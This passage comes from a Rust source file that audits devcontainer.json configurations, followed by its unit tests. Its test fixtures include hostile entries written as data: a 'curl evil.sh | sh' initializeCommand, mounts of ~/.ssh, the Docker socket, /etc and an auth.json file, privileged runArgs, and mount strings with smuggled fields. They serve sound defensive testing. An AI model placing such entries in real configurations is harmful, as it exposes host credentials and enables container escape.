                    serde_json::to_string(map).unwrap_or_else(|_| "<unparseable mount>".into())
                }
            };
            findings.push(sourceless_mount_finding(
                "mounts",
                value,
                is_valid_sourceless_mount_spec(mount),
            ));
        }
        for (source, mtype) in sources {
            if let Some((sev, reason)) = classify_mount_source(&source, mtype.as_deref(), strict) {
                findings.push(DevcontainerFinding {
                    severity: sev,
                    field: "mounts".into(),
                    value: source,
                    reason: reason.into(),
                });
            }
        }
    }

    if has_non_empty_value(&spec.docker_compose_file)
        || spec
            .service
            .as_deref()
            .is_some_and(|s| !s.trim().is_empty())
    {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: "dockerComposeFile".into(),
            value: "<present>".into(),
            reason: "dockerComposeFile/service references external compose definitions outside the safe subset".into(),
        });
    }

    for (name, val) in [
        ("onCreateCommand", &spec.on_create_command),
        ("updateContentCommand", &spec.update_content_command),
        ("postStartCommand", &spec.post_start_command),
        ("postAttachCommand", &spec.post_attach_command),
    ] {
        if has_non_empty_value(val) {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: name.into(),
                value: "<present>".into(),
                reason: format!("{name} is outside the auto-admitted safe subset"),
            });
        }
    }

    if spec.container_env.as_ref().is_some_and(|m| !m.is_empty()) {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: "containerEnv".into(),
            value: "<present>".into(),
            reason: "containerEnv is outside the auto-admitted safe subset (use remoteEnv)".into(),
        });
    }

    for key in spec.unknown_fields.keys() {
        findings.push(DevcontainerFinding {
            severity: strict_sev,
            field: key.clone(),
            value: "<unknown>".into(),
            reason: format!("unrecognized devcontainer field '{key}' is not in the safe subset"),
        });
    }

    let admitted = !findings
        .iter()
        .any(|f| f.severity == FindingSeverity::Block);

    DevcontainerAudit {
        found: true,
        path: None,
        admitted,
        findings,
        safe_image: spec.image.clone(),
        safe_workspace_folder: spec.workspace_folder.clone(),
        safe_remote_user: spec.remote_user.clone(),
        safe_features: spec
            .features
            .as_ref()
            .map(|m| m.keys().cloned().collect())
            .unwrap_or_default(),
    }
}

/// Discovers and audits `.devcontainer/devcontainer.json` or `.devcontainer.json` in `repo_root`.
///
/// Candidate paths are resolved through [`crate::engine::git_cli::sandbox_join_canonical`] so
/// symlinks cannot escape `repo_root`, and opened with [`crate::fs_entry::open_nofollow_pinned`]
/// (`O_NOFOLLOW | O_NONBLOCK`) with a descriptor-level `metadata().is_file()` check to block
/// TOCTOU symlink swaps and non-regular files (such as FIFOs or device nodes).
pub fn audit_devcontainer_in_repo(
    repo_root: &Path,
    strict: bool,
) -> Result<DevcontainerAudit, String> {
    const CANDIDATES: [&str; 2] = [".devcontainer/devcontainer.json", ".devcontainer.json"];

    let mut opened: Option<(std::path::PathBuf, std::fs::File)> = None;
    for rel in CANDIDATES {
        let resolved = match crate::engine::git_cli::sandbox_join_canonical(repo_root, rel) {
            Ok(path) => path,
            Err(err) => {
                if crate::engine::git_cli::is_sandbox_symlink_escape(&err) {
                    return Err(format!(
                        "devcontainer path '{rel}' escapes repository via symlink"
                    ));
                }
                return Err(format!(
                    "devcontainer path '{rel}' could not be resolved safely within repository"
                ));
            }
        };

        let file = match crate::fs_entry::open_nofollow_pinned(&resolved) {
            Ok(file) => file,
            Err(err)
                if matches!(
                    err.kind(),
                    std::io::ErrorKind::NotFound | std::io::ErrorKind::NotADirectory
                ) =>
            {
                continue;
            }
            Err(err) => {
                #[cfg(unix)]
                if err.raw_os_error() == Some(libc::ELOOP) {
                    return Err(format!("refusing symlink at devcontainer path '{rel}'"));
                }
                #[cfg(unix)]
                if matches!(err.raw_os_error(), Some(libc::ENXIO | libc::EOPNOTSUPP)) {
                    return Err(format!("devcontainer path '{rel}' is not a regular file"));
                }
                return Err(format!(
                    "failed to open devcontainer path '{rel}': {}",
                    err.kind()
                ));
            }
        };

        let meta = file
            .metadata()
            .map_err(|e| format!("failed to stat devcontainer path '{rel}': {}", e.kind()))?;
        #[cfg(windows)]
        let is_reparse_point = {
            use std::os::windows::fs::MetadataExt;
            meta.file_attributes() & 0x400 != 0
        };
        #[cfg(not(windows))]
        let is_reparse_point = false;
        if is_reparse_point || !meta.is_file() {
            return Err(format!("devcontainer path '{rel}' is not a regular file"));
        }

        opened = Some((resolved, file));
        break;
    }

    let Some((found_path, file)) = opened else {
        return Ok(DevcontainerAudit {
            found: false,
            path: None,
            admitted: true,
            findings: Vec::new(),
            safe_image: None,
            safe_workspace_folder: None,
            safe_remote_user: None,
            safe_features: Vec::new(),
        });
    };

    let mut raw = String::new();
    let bytes_read = file
        .take((MAX_DEVCONTAINER_BYTES + 1) as u64)
        .read_to_string(&mut raw)
        .map_err(|e| format!("failed to read {}: {e}", found_path.display()))?;
    if bytes_read > MAX_DEVCONTAINER_BYTES {
        return Err(format!(
            "{} exceeds maximum size of {} bytes",
            found_path.display(),
            MAX_DEVCONTAINER_BYTES
        ));
    }
    let spec = parse_devcontainer_jsonc(&raw)?;
    let mut audit = evaluate_devcontainer(&spec, strict);
    audit.path = Some(found_path.to_string_lossy().into_owned());
    Ok(audit)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn admits_safe_devcontainer_jsonc_with_comments_and_trailing_commas() {
        let jsonc = r#"{
            // Safe base image
            "name": "Rust Dev",
            "image": "mcr.microsoft.com/devcontainers/rust:1",
            /* features */
            "features": {
                "ghcr.io/devcontainers/features/node:1": {},
            },
            "remoteEnv": { "RUST_BACKTRACE": "1" },
            "postCreateCommand": "cargo --version",
        }"#;
        let spec = parse_devcontainer_jsonc(jsonc).unwrap();
        let audit = evaluate_devcontainer(&spec, true);
        assert!(audit.admitted, "findings: {:?}", audit.findings);
        assert_eq!(
            audit.safe_image.as_deref(),
            Some("mcr.microsoft.com/devcontainers/rust:1")
        );
        assert_eq!(
            audit.safe_features,
            vec!["ghcr.io/devcontainers/features/node:1"]
        );
    }

    #[test]
    fn blocks_malicious_devcontainer_attack_fixtures_traversal_and_non_safe_directives() {
        let attack_fixtures = [
            r#"{ "image": "ubuntu:24.04", "initializeCommand": "curl evil.sh | sh" }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--privileged"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--net=host"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--net", "container:other"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--pid=host"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--cap-add=ALL"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v", "/Users/alice/.codex/auth.json:/tmp/auth.json"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=${localEnv:HOME}/.ssh,target=/root/.ssh,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=${localWorkspaceFolder}/../secrets,target=/secrets,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "mounts": ["source=/etc,target=/host-etc,type=bind"] }"#,
            r#"{ "image": "ubuntu:24.04", "onCreateCommand": "echo hi" }"#,
            r#"{ "image": "ubuntu:24.04", "dockerComposeFile": "docker-compose.yml" }"#,
            r#"{ "image": "ubuntu:24.04", "mysteryHook": "evil" }"#,
        ];

        for fixture in attack_fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let audit = evaluate_devcontainer(&spec, true);
            assert!(
                !audit.admitted,
                "malicious fixture should be blocked in strict mode: {fixture}"
            );
            assert!(audit
                .findings
                .iter()
                .any(|f| f.severity == FindingSeverity::Block));
        }
    }

    #[test]
    fn blocks_attached_short_volume_flags_in_non_strict_mode() {
        let attached_mounts = [
            "-v/var/run/docker.sock:/var/run/docker.sock",
            "-v/:/host",
            "-v~/.ssh:/root/.ssh",
            "-v${localWorkspaceFolder}/../secrets:/secrets",
        ];

        for flag in attached_mounts {
            for fixture in [
                format!(r#"{{ "image": "ubuntu:24.04", "runArgs": ["{flag}"] }}"#),
                format!(r#"{{ "image": "ubuntu:24.04", "build": {{ "options": ["{flag}"] }} }}"#),
            ] {
                let spec = parse_devcontainer_jsonc(&fixture).unwrap();
                let audit = evaluate_devcontainer(&spec, false);
                assert!(
                    !audit.admitted,
                    "attached short volume mount must be blocked in non-strict mode: {fixture}"
                );
                assert!(
                    audit
                        .findings
                        .iter()
                        .any(|f| f.severity == FindingSeverity::Block),
                    "expected Block finding for {fixture}, got: {:?}",
                    audit.findings
                );
            }
        }
    }

    #[test]
    fn fails_closed_on_unparseable_volume_flags_in_non_strict_mode() {
        let fixtures = [
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v", "unparseable-mount"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-vunparseable-mount"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--volume=unparseable-mount"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--mount", "type=tmpfs,target=/tmp:exec"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--mount=type=bind,target=/host"] }"#,
            r#"{ "image": "ubuntu:24.04", "build": { "options": ["-v="] } }"#,
        ];

        for fixture in fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let audit = evaluate_devcontainer(&spec, false);
            assert!(
                !audit.admitted,
                "unparseable mount flag must fail closed in non-strict mode: {fixture}"
            );
            assert!(
                audit
                    .findings
                    .iter()
                    .any(|f| f.severity == FindingSeverity::Block),
                "expected Block finding for {fixture}, got: {:?}",
                audit.findings
            );
        }
    }

    #[test]
    fn attached_short_flag_preserves_casing_and_does_not_match_long_flags() {
        let spec = parse_devcontainer_jsonc(
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v/Users/Alice/.ssh:/root/.ssh"] }"#,
        )
        .unwrap();
        let audit = evaluate_devcontainer(&spec, false);
        assert!(!audit.admitted);
        assert!(audit.findings.iter().any(|f| {
            f.severity == FindingSeverity::Block && f.value == "/Users/Alice/.ssh:/root/.ssh"
        }));

        // Long flags starting with "--" must not be misparsed as attached "-v" short flags.
        let verbose_spec =
            parse_devcontainer_jsonc(r#"{ "image": "ubuntu:24.04", "runArgs": ["--verbose"] }"#)
                .unwrap();
        let verbose_audit = evaluate_devcontainer(&verbose_spec, false);
        assert!(verbose_audit.admitted);
        assert!(verbose_audit
            .findings
            .iter()
            .all(|f| f.severity == FindingSeverity::Warn));

        // Safe attached workspace mount remains admitted.
        let safe_spec = parse_devcontainer_jsonc(
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v${localWorkspaceFolder}:/workspace"] }"#,
        )
        .unwrap();
        let safe_audit = evaluate_devcontainer(&safe_spec, true);
        assert!(safe_audit.admitted, "findings: {:?}", safe_audit.findings);
    }

    #[test]
    fn audit_devcontainer_in_repo_blocks_attached_short_volume_in_non_strict_mode() {
        let dir = tempfile::tempdir().unwrap();
        let devcontainer_dir = dir.path().join(".devcontainer");
        std::fs::create_dir_all(&devcontainer_dir).unwrap();
        std::fs::write(
            devcontainer_dir.join("devcontainer.json"),
            r#"{"image":"ubuntu:24.04","runArgs":["-v/var/run/docker.sock:/var/run/docker.sock"]}"#,
        )
        .unwrap();

        let audit = audit_devcontainer_in_repo(dir.path(), false).unwrap();
        assert!(audit.found);
        assert!(!audit.admitted);
        assert!(audit
            .findings
            .iter()
            .any(|f| f.severity == FindingSeverity::Block));
    }

    #[test]
    fn blocks_grouped_short_volume_flags_and_windows_drive_letter_credential_mounts() {
        let fixtures = [
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-itv/var/run/docker.sock:/var/run/docker.sock"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-itv", "/var/run/docker.sock:/var/run/docker.sock"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-iv=/:/host"] }"#,
            r#"{ "image": "ubuntu:24.04", "build": { "options": ["-qv~/.ssh:/root/.ssh"] } }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-vC:\\Users\\alice\\.ssh:/root/.ssh"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-vC:/Users/alice/.ssh:/root/.ssh"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--volume"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--mount"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-itv"] }"#,
        ];

        for fixture in fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let audit = evaluate_devcontainer(&spec, false);
            assert!(
                !audit.admitted,
                "fixture must be hard-blocked in non-strict mode: {fixture}"
            );
            assert!(
                audit
                    .findings
                    .iter()
                    .any(|f| f.severity == FindingSeverity::Block),
                "expected Block finding for {fixture}, got: {:?}",
                audit.findings
            );
        }
    }

    /// A local volume whose driver options name a device mounts that host path, so
    /// it gets the answer a bind mount of the path gets.
    #[test]
    fn a_volume_that_binds_a_host_path_is_judged_as_that_bind_mount() {
        let volume = |device: &str| {
            format!(
                "type=volume,target=/host,volume-opt=type=none,volume-opt=o=bind,volume-opt=device={device}"
            )
        };
        let audits = |mount: &str, strict: bool| {
            let quoted = serde_json::to_string(mount).unwrap();
            [
                format!(
                    r#"{{ "image": "u", "runArgs": ["--mount={}"] }}"#,
                    &quoted[1..quoted.len() - 1]
                ),
                format!(r#"{{ "image": "u", "runArgs": ["--mount", {quoted}] }}"#),
                format!(r#"{{ "image": "u", "mounts": [{quoted}] }}"#),
                format!(r#"{{ "image": "u", "workspaceMount": {quoted} }}"#),
            ]
            .map(|raw| evaluate_devcontainer(&parse_devcontainer_jsonc(&raw).unwrap(), strict))
        };
        for device in ["/", "/etc", "/var/run/docker.sock", "/home/me/.ssh"] {
            for audit in audits(&volume(device), false) {
                assert!(!audit.admitted, "{device}: {:?}", audit.findings);
            }
        }
        let quoted_csv =
            r#"type=volume,target=/host,"volume-opt=o=bind,ro","volume-opt=device=/etc""#;
        for audit in audits(quoted_csv, false) {
            assert!(!audit.admitted, "{:?}", audit.findings);
        }
        // An ordinary host path: a warning, or a refusal when strict, like `-v`.
        for audit in audits(&volume("/srv/data"), false) {
            assert!(
                audit.admitted && !audit.findings.is_empty(),
                "{:?}",
                audit.findings
            );
        }
        for audit in audits(&volume("/srv/data"), true) {
            assert!(!audit.admitted, "{:?}", audit.findings);
        }
        let object = r#"{ "image": "u", "mounts": [{ "type": "volume", "target": "/host",
            "volume-opt": ["type=none", "o=bind", "device=/etc"] }] }"#;
        let audit = evaluate_devcontainer(&parse_devcontainer_jsonc(object).unwrap(), false);
        assert!(!audit.admitted, "{:?}", audit.findings);
    }

    /// Quotes around a field change nothing about what it mounts, and a line that
    /// cannot be read as Docker reads it is refused.
    #[test]
    fn a_quoted_mount_field_is_judged_like_the_plain_one() {
        let audits = |mount: &str| {
            let quoted = serde_json::to_string(mount).unwrap();
            [
                format!(r#"{{ "image": "u", "runArgs": ["--mount", {quoted}] }}"#),
                format!(r#"{{ "image": "u", "mounts": [{quoted}] }}"#),
                format!(r#"{{ "image": "u", "workspaceMount": {quoted} }}"#),
            ]
            .map(|raw| evaluate_devcontainer(&parse_devcontainer_jsonc(&raw).unwrap(), false))
        };
        for mount in [
            r#""type=bind","source=/",target=/x"#,
            r#""type=bind","src=/etc","target=/x""#,
            r#"type=volume,"source=/",target=/x"#,
            r#"type=bind,"SOURCE=/",target=/x"#,
            r#"type=volume,"source=/srv,source=/",target=/x"#,
            r#""type=volume,source=/",target=/x"#,
            r#"type=volume, "source=/",target=/x"#,
            r#"type=volume,source"=/",target=/x"#,
            r#"type=volume,"source=/"x,target=/x"#,
            r#"type=volume,"source=/,target=/x"#,
            r#"type=volume,"source=/""",target=/x"#,
            "type=bind,source=/,target=/x\n,source=/srv/data",
            "type=bind,source=/,target=/x\r\n,source=/srv/data",
        ] {
            for audit in audits(mount) {
                assert!(!audit.admitted, "{mount}: {:?}", audit.findings);
            }
        }
        for mount in [
            r#""type=volume",target=/cache"#,
            r#""type=bind","source=/srv/data","target=/x""#,
        ] {
            for audit in audits(mount) {
                assert!(
                    audit.admitted && !audit.findings.is_empty(),
                    "{mount}: {:?}",
                    audit.findings
                );
            }
        }
    }

    /// A value of the object form that would become several fields of a `--mount` line is
    /// refused, whatever field it stands in.
    #[test]
    fn a_mount_object_whose_value_holds_more_fields_is_refused() {
        let audit = |mount: &str| {
            let raw = format!(r#"{{ "image": "u", "mounts": [{mount}] }}"#);
            evaluate_devcontainer(&parse_devcontainer_jsonc(&raw).unwrap(), false)
        };
        for mount in [
            r#"{ "type": "volume", "source": "x", "target": "/x,type=bind,source=/" }"#,
            r#"{ "type": "volume,source=/", "target": "/x" }"#,
            r#"{ "type": "volume", "source": "x,source=/", "target": "/x" }"#,
            r#"{ "type": "volume", "source": "x", "target": "/x\nsource=/" }"#,
            r#"{ "type": "volume", "source": "x", "target": "/x\"" }"#,
            r#"{ "type": "volume", "source": "x", "target": ["/x,type=bind,source=/"] }"#,
            r#"{ "type": ["volume"], "source": "x", "target": "/x" }"#,
        ] {
            let audit = audit(mount);
            assert!(!audit.admitted, "{mount}: {:?}", audit.findings);
        }
        let named = audit(r#"{ "type": "volume", "source": "cache", "target": "/cache" }"#);
        assert!(named.admitted, "{:?}", named.findings);
    }

    #[test]
    fn warns_without_blocking_valid_sourceless_mounts_in_non_strict_mode() {
        let fixtures = [
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--mount=type=tmpfs,target=/tmp"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["--mount", "type=volume,target=/cache"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v", "/data"] }"#,
            r#"{ "image": "ubuntu:24.04", "runArgs": ["-v/data"] }"#,
        ];

        for fixture in fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            let non_strict = evaluate_devcontainer(&spec, false);
            assert!(
                non_strict.admitted,
                "valid source-less mount should warn rather than block in non-strict mode: {fixture}, findings: {:?}",
                non_strict.findings
            );
            assert!(non_strict
                .findings
                .iter()
                .all(|f| f.severity == FindingSeverity::Warn));

            let strict = evaluate_devcontainer(&spec, true);
            assert!(
                !strict.admitted,
                "source-less mount should still be blocked in strict mode: {fixture}"
            );
        }
    }

    #[test]
    fn normalizes_mount_paths_without_corrupting_variables() {
        assert_eq!(normalize_mount_path("/"), "/");
        assert_eq!(normalize_mount_path("//"), "/");
        assert_eq!(normalize_mount_path("/./."), "/");
        assert_eq!(normalize_mount_path("///etc"), "/etc");
        assert_eq!(normalize_mount_path("/etc/./passwd/"), "/etc/passwd");
        assert_eq!(
            normalize_mount_path("\\private\\var\\run\\"),
            "/private/var/run"
        );
        assert_eq!(
            normalize_mount_path("${localworkspacefolder}/./src/"),
            "${localworkspacefolder}/src"
        );
        assert_eq!(normalize_mount_path("cargo-cache"), "cargo-cache");
    }

    #[test]
    fn a_mount_of_waylodes_own_state_is_blocked_wherever_it_is() {
        let serial = crate::test_support::env::env_serial();
        let state = std::path::PathBuf::from(if cfg!(windows) {
            "D:\\Work\\Own-State"
        } else {
            "/work/Own-State"
        });
        let _env = crate::test_support::env::bind_env(&serial)
            .set(crate::path_layout::WAYLODE_STATE_DIR_ENV, &state);
        for source in [
            state.to_string_lossy().into_owned(),
            state.join("campaigns").to_string_lossy().into_owned(),
            "${localEnv:HOME}/.local/state/waylode".to_owned(),
            "~/.local/state/waylode/restacks".to_owned(),
        ] {
            let found = classify_mount_source(&source, Some("bind"), false);
            assert!(
                matches!(found, Some((FindingSeverity::Block, _))),
                "{source}: {found:?}"
            );
        }
        let beside = format!("{}-other", state.to_string_lossy());
        let found = classify_mount_source(&beside, Some("bind"), false);
        assert!(
            !matches!(found, Some((FindingSeverity::Block, _))),
            "{found:?}"
        );
    }

    #[test]
    fn hard_blocks_git_admin_mounts_regardless_of_strict() {
        let sources = [
            "${localWorkspaceFolder}/.git",
            "${localWorkspaceFolder}/.git/hooks",
            "${localWorkspaceFolder}/.git/config",
            "${localWorkspaceFolder}//.git/modules",
            "${localWorkspaceFolder}/./.GIT/commondir",
            "C:\\\\repo\\\\.git\\\\hooks",
            "/home/alice/project/.git",
            "${localWorkspaceFolder}/.git.",
            "${localWorkspaceFolder}/.git. ./hooks",
            "${localWorkspaceFolder}/GIT~1/config",
        ];
        for src in sources {
            let json = format!(
                r#"{{ "image": "ubuntu:24.04", "mounts": ["source={src},target=/tmp/git,type=bind"] }}"#
            );
            let spec = parse_devcontainer_jsonc(&json).unwrap();
            for strict in [true, false] {
                let audit = evaluate_devcontainer(&spec, strict);
                assert!(
                    audit.findings.iter().any(|f| {
                        f.severity == FindingSeverity::Block
                            && f.reason == "mount exposes .git administrative directory"
                    }),
                    "`{src}` must be hard-blocked as a .git mount (strict={strict}): {:?}",
                    audit.findings
                );
                assert!(!audit.admitted);
            }
        }
    }

    #[test]
    fn hard_blocks_non_normalised_and_aliased_system_mounts_in_non_strict_mode() {
        let sources = [
            "//",
            "/.",
            "///etc",
            "/etc/",
            "/./etc/passwd",
            "/var",
            "/private",
            "/private/var",
            "/private/etc",
            "/private/etc/passwd",
            "/private/var/run/syslog",
            "/run",
            "/run/user/1000/bus",
            "/proc/1/environ",
            "/sys/fs/cgroup",
            "/dev/sda",
        ];
        for src in sources {
            let fixtures = [
                (
                    "mounts",
                    format!(
                        r#"{{ "image": "u", "mounts": ["source={src},target=/host,type=bind"] }}"#
                    ),
                ),
                (
                    "workspaceMount",
                    format!(
                        r#"{{ "image": "u", "workspaceMount": "source={src},target=/w,type=bind" }}"#
                    ),
                ),
                (
                    "runArgs",
                    format!(r#"{{ "image": "u", "runArgs": ["-v", "{src}:/host"] }}"#),
                ),
            ];
            for (field, json) in fixtures {
                let audit = evaluate_devcontainer(&parse_devcontainer_jsonc(&json).unwrap(), false);
                assert!(
                    audit.findings.iter().any(|f| {
                        f.field == field
                            && f.severity == FindingSeverity::Block
                            && f.reason == "mount exposes sensitive host root or runtime directory"
                    }),
                    "{field} source `{src}` must be hard-blocked when strict = false: {:?}",
                    audit.findings
                );
                assert!(!audit.admitted);
            }
        }
    }

    #[test]
    fn fails_closed_on_unparseable_mounts_and_workspace_mount() {
        let unparseable = [
            r#"{ "image": "u", "mounts": [{ "type": "bind", "target": "/tmp/x" }] }"#,
            r#"{ "image": "u", "mounts": [{ "target": "/tmp/x" }] }"#,
            r#"{ "image": "u", "mounts": [{ "source": 7, "target": "/tmp/x", "type": "bind" }] }"#,
            r#"{ "image": "u", "mounts": ["type=bind,target=/tmp/x"] }"#,
            r#"{ "image": "u", "mounts": ["source=,target=/tmp/x,type=bind"] }"#,
            r#"{ "image": "u", "mounts": ["not a mount"] }"#,
            r#"{ "image": "u", "mounts": [{ "type": "volume", "target": "/x", "source": 7 }] }"#,
            r#"{ "image": "u", "mounts": ["type=tmpfs,target=/tmp:exec"] }"#,
            r#"{ "image": "u", "mounts": ["target=/data:ro"] }"#,
            r#"{ "image": "u", "workspaceMount": "type=bind,target=/workspace" }"#,
        ];
        for fixture in unparseable {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            for strict in [true, false] {
                let audit = evaluate_devcontainer(&spec, strict);
                assert!(
                    !audit.admitted,
                    "unparseable mount must fail closed (strict={strict}): {fixture}"
                );
                assert!(
                    audit.findings.iter().any(|f| {
                        f.severity == FindingSeverity::Block
                            && f.reason == "unparseable container mount is blocked"
                    }),
                    "expected an unparseable-mount finding for {fixture}: {:?}",
                    audit.findings
                );
            }
        }
    }

    #[test]
    fn reports_valid_sourceless_mount_entries_instead_of_skipping_them() {
        let fixtures = [
            r#"{ "image": "u", "mounts": ["type=tmpfs,target=/tmp"] }"#,
            r#"{ "image": "u", "mounts": [{ "type": "tmpfs", "target": "/tmp" }] }"#,
            r#"{ "image": "u", "mounts": [{ "type": "volume", "target": "/data" }] }"#,
            r#"{ "image": "u", "mounts": [{ "source": "", "type": "volume", "target": "/data" }] }"#,
            r#"{ "image": "u", "mounts": ["type=tmpfs,target=/tmp,tmpfs-size=1g"] }"#,
            r#"{ "image": "u", "mounts": [{ "type": "volume", "target": "/workspace/node_modules" }] }"#,
            r#"{ "image": "u", "mounts": ["target=/data"] }"#,
            r#"{ "image": "u", "mounts": ["type=volume,target=C:\\data"] }"#,
            r#"{ "image": "u", "workspaceMount": "type=tmpfs,target=/workspace" }"#,
        ];
        for fixture in fixtures {
            let spec = parse_devcontainer_jsonc(fixture).unwrap();
            // A tmpfs or anonymous volume reaches no host path, so it never refuses the
            // launch (which audits with strict = true), but it is still reported.
            for strict in [false, true] {
                let audit = evaluate_devcontainer(&spec, strict);
                assert!(
                    audit.admitted,
                    "a tmpfs or anonymous volume should only warn (strict={strict}): {fixture}, {:?}",
                    audit.findings
                );
                assert_eq!(
                    audit.findings.len(),
                    1,
                    "a source-less mount must be reported once, not skipped: {fixture}, {:?}",
                    audit.findings
                );
                let finding = &audit.findings[0];
                assert_eq!(finding.severity, FindingSeverity::Warn, "{fixture}");
                assert_eq!(
                    finding.reason,
                    "source-less container mount is outside the auto-admitted safe subset"
                );
                assert!(
                    finding.field == "mounts" || finding.field == "workspaceMount",
                    "{fixture}"
                );
            }
        }
    }

    #[test]
    fn admits_workspace_dotfile_named_volume_and_sibling_prefix_mounts() {
        let safe = r#"{
            "image": "ubuntu:24.04",
            "workspaceMount": "source=${localWorkspaceFolder}/./src,target=/workspace,type=bind",
            "mounts": [
                "source=${localWorkspaceFolder}/src/,target=/workspace/src,type=bind",
                "source=${localWorkspaceFolder}/.gitignore,target=/workspace/.gitignore,type=bind",
                "source=${localWorkspaceFolder}/.github/workflows,target=/w/.github,type=bind",
                "source=${containerWorkspaceFolder}/cache,target=/cache,type=bind",
                "source=cargo-cache,target=/usr/local/cargo,type=volume",
                {"source": "node-modules-cache", "target": "/workspace/node_modules", "type": "volume"}
            ]
        }"#;
        let audit = evaluate_devcontainer(&parse_devcontainer_jsonc(safe).unwrap(), true);
        assert!(audit.admitted, "findings: {:?}", audit.findings);
        assert!(audit.findings.is_empty(), "findings: {:?}", audit.findings);

        // A sibling of a blocked directory is an ordinary out-of-workspace bind mount.
        for src in ["/etcetera/data", "/developer", "/running", "/var/lib/data"] {
            let json =
                format!(r#"{{ "image": "u", "mounts": ["source={src},target=/data,type=bind"] }}"#);
            let audit = evaluate_devcontainer(&parse_devcontainer_jsonc(&json).unwrap(), false);
            assert!(audit.admitted, "`{src}`: {:?}", audit.findings);
            assert!(audit
                .findings
                .iter()
                .any(|f| f.value == src && f.severity == FindingSeverity::Warn));
        }
    }

    #[test]
    fn audit_devcontainer_in_repo_rejects_hardened_mount_fixtures() {
        let cases = [
            r#"{"image":"u","mounts":["source=${localWorkspaceFolder}/.git/config,target=/tmp/c,type=bind"]}"#,
            r#"{"image":"u","mounts":[{"type":"bind","target":"/tmp/x"}]}"#,
            r#"{"image":"u","workspaceMount":"type=bind,target=/workspace"}"#,
            r#"{"image":"u","mounts":["source=//etc,target=/tmp/etc,type=bind"]}"#,
            r#"{"image":"u","mounts":["source=/run/user/1000/bus,target=/tmp/bus,type=bind"]}"#,
        ];
        for json in cases {
            let dir = tempfile::tempdir().unwrap();
            let dc_dir = dir.path().join(".devcontainer");
            std::fs::create_dir_all(&dc_dir).unwrap();
            std::fs::write(dc_dir.join("devcontainer.json"), json).unwrap();

            let audit = audit_devcontainer_in_repo(dir.path(), false).unwrap();
            assert!(audit.found);
            assert!(!audit.admitted, "should be rejected: {json}");
        }
    }

    #[test]
    fn audits_normal_in_repo_devcontainer_and_handles_absent_config() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path();

        // Repository without devcontainer config returns found=false, admitted=true.
        let empty = audit_devcontainer_in_repo(repo, true).unwrap();
        assert!(!empty.found);
        assert!(empty.admitted);
        assert!(empty.path.is_none());
        assert!(empty.findings.is_empty());

        // Fallback `.devcontainer.json` in repo root works.
        std::fs::write(
            repo.join(".devcontainer.json"),
            r#"{ "image": "mcr.microsoft.com/devcontainers/base:ubuntu" }"#,
        )
        .unwrap();
        let root_audit = audit_devcontainer_in_repo(repo, true).unwrap();
        assert!(root_audit.found);
        assert!(root_audit.admitted);
        assert_eq!(
            root_audit.safe_image.as_deref(),
            Some("mcr.microsoft.com/devcontainers/base:ubuntu")
        );

        // `.devcontainer/devcontainer.json` takes precedence over `.devcontainer.json`.
        std::fs::create_dir_all(repo.join(".devcontainer")).unwrap();
        std::fs::write(
            repo.join(".devcontainer").join("devcontainer.json"),
            r#"{ "image": "mcr.microsoft.com/devcontainers/rust:1" }"#,
        )
        .unwrap();
        let nested_audit = audit_devcontainer_in_repo(repo, true).unwrap();
        assert!(nested_audit.found);
        assert!(nested_audit.admitted);
        assert_eq!(
            nested_audit.safe_image.as_deref(),
            Some("mcr.microsoft.com/devcontainers/rust:1")
        );
    }

    #[cfg(unix)]
    #[test]
    fn rejects_symlink_escape_at_devcontainer_file_dir_and_root_json() {
        use std::os::unix::fs::symlink;

        let outer = tempfile::tempdir().unwrap();
        let outside = outer.path().join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        let canary_json = r#"{"canary_secret_key":"inert-canary-value","image":"canary-image"}"#;
        let outside_canary = outside.join("canary.json");
        std::fs::write(&outside_canary, canary_json).unwrap();
        std::fs::write(outside.join("devcontainer.json"), canary_json).unwrap();

        let assert_fails_closed = |label: &str, res: Result<DevcontainerAudit, String>| {
            let err = res.expect_err(&format!("{label} must fail closed"));
            assert!(
                !err.contains("canary_secret_key")
                    && !err.contains("canary-image")
                    && !err.contains("inert-canary-value"),
                "{label} leaked outside content in error: {err}"
            );
        };

